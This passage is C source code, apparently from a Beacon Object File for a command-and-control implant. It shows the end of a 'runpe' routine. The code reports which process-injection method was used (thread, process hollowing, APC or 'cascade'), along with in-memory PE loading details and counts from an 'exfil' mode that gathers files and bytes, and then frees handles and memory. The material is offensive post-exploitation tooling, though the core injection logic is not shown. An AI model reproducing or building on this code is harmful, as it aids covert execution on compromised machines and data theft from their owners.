        outBuf[totalOut] = 0;
        if (totalOut > 0) BeaconPrintf(0, "%s\n", outBuf);
        const char *tname = isThread ? "thread" : ((cascadeReady && isCascade) ? "cascade" : (isHollow ? "hollow" : "apc"));
        BeaconPrintf(0, "[runpe] OK pid=%lu tech=%s map=%s relocs=%d iat=%d iatMiss=%d tls=%d pdata=%u exit=%d exitCode=%08lx out=%luB time=%lums\n",
            pi.dwProcessId, tname, usedSection ? "section" : "va", mi.relocFix, mi.iatFix, mi.iatMiss, mi.cbCount, mi.pdataSz / 12u, exited, (unsigned long)exitCode, totalOut, waited);
        if (exfilMode) {
            BeaconPrintf(0, "[runpe] exfil slots=0x%x exfilFiles=%d exfilBytes=%llu cfIat=%d crtIat=%d\n",
                exActiveMask, exFiles, exBytes, exfilIat, exfilCrt);
        }
        if (exSnap) { VirtualFree(exSnap, 0, MEM_RELEASE); exSnap = NULL; }
        SecureZeroMemory(outBuf, 65536); VirtualFree(outBuf, 0, MEM_RELEASE);
    }

done_sec:
    if (usedSection && lview) { UnmapViewOfFile(lview); lview = NULL; }
    if (lview) VirtualFree(lview, 0, MEM_RELEASE);
    if (hSec) CloseHandle(hSec);
    if (pe) { SecureZeroMemory(pe, peLen); VirtualFree(pe, 0, MEM_RELEASE); }
done_handles:
    for (int i = 0; i < EXFIL_MAX_FILES; i++) if (artRd[i]) { CloseHandle(artRd[i]); artRd[i] = NULL; }
    if (hOutRd) CloseHandle(hOutRd);
    if (hOutWr) CloseHandle(hOutWr);
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (hostExe) VirtualFree(hostExe, 0, MEM_RELEASE);
    if (cmdLine) VirtualFree(cmdLine, 0, MEM_RELEASE);
    if (fullCmd) VirtualFree(fullCmd, 0, MEM_RELEASE);
}
